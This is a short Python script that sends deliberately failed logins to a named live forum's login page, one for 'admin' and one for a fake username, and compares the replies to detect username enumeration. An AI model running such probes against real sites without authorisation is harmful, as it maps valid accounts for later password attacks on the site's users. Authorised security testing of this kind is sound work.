import requests
import re

url = "https://forum.1win.com/login/"
headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/123.0.0.0",
}

session = requests.Session()
r = session.get(url, headers=headers)
csrf = re.search(r'name="csrfKey" value="([a-f0-9]+)"', r.text).group(1)

def test_login(auth):
    data = {"_processLogin": "usernamepassword", "auth": auth, "password": "WrongPassword123!", "csrfKey": csrf}
    resp = session.post(url, data=data, headers=headers)
    print(f"Login for {auth}: {resp.status_code}")
    res = re.findall(r"incorrect|invalid|not found|wrong|error|does not", resp.text.lower())
    print(f"Keywords: {res}")
    return resp.text

# Use a definitely taken username
print("--- REAL USER ---")
body_real = test_login("admin")
print("--- FAKE USER ---")
body_fake = test_login("xzxzxzxz_fake_777_qwerty")

if body_real == body_fake:
    print("Login responses are identical (No enumeration).")
else:
    print("Login responses DIFFER! Check for enumeration.")
    # Extract error message
    err_real = re.search(r"<div[^>]*id='elErrorMessage'[^>]*>(.*?)</div>", body_real, re.DOTALL)
    err_fake = re.search(r"<div[^>]*id='elErrorMessage'[^>]*>(.*?)</div>", body_fake, re.DOTALL)
    print(f"Real Error: {err_real.group(1).strip() if err_real else 'None'}")
    print(f"Fake Error: {err_fake.group(1).strip() if err_fake else 'None'}")
